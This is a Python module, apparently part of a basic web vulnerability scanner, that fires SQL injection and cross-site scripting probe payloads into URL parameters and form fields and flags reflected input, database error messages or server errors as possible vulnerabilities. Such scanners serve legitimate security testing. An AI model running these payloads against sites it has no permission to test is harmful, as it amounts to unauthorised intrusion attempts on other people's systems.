# injector.py
import requests
from urllib.parse import urlencode, urlparse, parse_qs
from utils import safe_get, safe_post, make_session

# payloads
SQLI_PAYLOADS = [
    "' OR '1'='1",
    "' OR '1'='1' -- ",
    "\" OR \"\"=\"",
    "' OR SLEEP(2) -- "
]
XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "\" onerror=\"alert(1)\" src=x"
]

# DB error signatures
SQL_ERROR_PATTERNS = [
    "you have an error in your sql syntax",
    "unclosed quotation mark after the character string",
    "sql syntax.*mysql",
    "warning: mysql",
    "syntax error at or near",
    "pdoexception",
    "mysql_fetch_array()",
    "unterminated quoted string",
    "pg_query():"
]

def looks_like_sql_error(text):
    if not text:
        return False
    txt = text.lower()
    for pat in SQL_ERROR_PATTERNS:
        if pat in txt:
            return True
    return False

def test_get_param(url, param, payload, session=None, verbose=False):
    session = session or make_session()
    parsed = urlparse(url)
    qs = parse_qs(parsed.query)
    if not qs:
        return False, None, ""
    new_qs = {k: v for k, v in qs.items()}
    new_qs[param] = [payload]
    base = url.split('?')[0]
    query = urlencode({k: v[0] for k, v in new_qs.items()})
    target = base + "?" + query
    if verbose:
        print(f"[test_get_param] GET {target}")
    try:
        r = session.get(target, timeout=10)
    except requests.RequestException as e:
        if verbose:
            print("[!] request failed:", e)
        return False, None, ""
    body = r.text or ""
    reflected = payload in body
    sql_err = looks_like_sql_error(body)
    # also flag unusual status codes (500) as possible vulnerability indicator
    status_flag = (r.status_code >= 500)
    return (reflected or sql_err or status_flag), r.status_code, body

def submit_form(form, payload, session=None, verbose=False):
    session = session or make_session()
    action = form.get("action")
    method = form.get("method", "get").lower()
    inputs = form.get("inputs", [])
    data = {}
    placed = False
    for inp in inputs:
        name = inp.get("name")
        typ = (inp.get("type") or "").lower()
        if not placed and typ in ("", "text", "search", "textarea"):
            data[name] = payload
            placed = True
        else:
            data[name] = inp.get("value") or "test"
    if not data:
        data = {"input": payload}
    if verbose:
        print(f"[submit_form] {method.upper()} {action} data={data}")
    try:
        if method == "post":
            r = session.post(action, data=data, timeout=10)
        else:
            r = session.get(action, params=data, timeout=10)
    except requests.RequestException as e:
        if verbose:
            print("[!] form submit failed:", e)
        return False, None, ""
    body = r.text or ""
    reflected = payload in body
    sql_err = looks_like_sql_error(body)
    status_flag = (r.status_code >= 500)
    return (reflected or sql_err or status_flag), r.status_code, body

def run_injections(urls, forms, session=None, verbose=False):
    session = session or make_session()
    results = []
    tested = 0

    for url in urls:
        parsed = urlparse(url)
        qs = parse_qs(parsed.query)
        if qs:
            for param in qs.keys():
                for p in SQLI_PAYLOADS + XSS_PAYLOADS:
                    tested += 1
                    vulnerable, code, body = test_get_param(url, param, p, session=session, verbose=verbose)
                    result = {
                        "type": "sqli/xss",
                        "target": url,
                        "param": param,
                        "payload": p,
                        "status": code or "N/A",
                        "vulnerable": "YES" if vulnerable else "NO"
                    }
                    results.append(result)

    for form in forms:
        for p in SQLI_PAYLOADS + XSS_PAYLOADS:
            tested += 1
            vulnerable, code, body = submit_form(form, p, session=session, verbose=verbose)
            result = {
                "type": "sqli/xss",
                "target": form.get("action"),
                "param": ",".join([i.get("name") for i in form.get("inputs", [])]),
                "payload": p,
                "status": code or "N/A",
                "vulnerable": "YES" if vulnerable else "NO"
            }
            results.append(result)

    if verbose:
        print(f"[+] Tested {tested} payloads, found {sum(1 for r in results if r['vulnerable']=='YES')} potential issues")

    return results
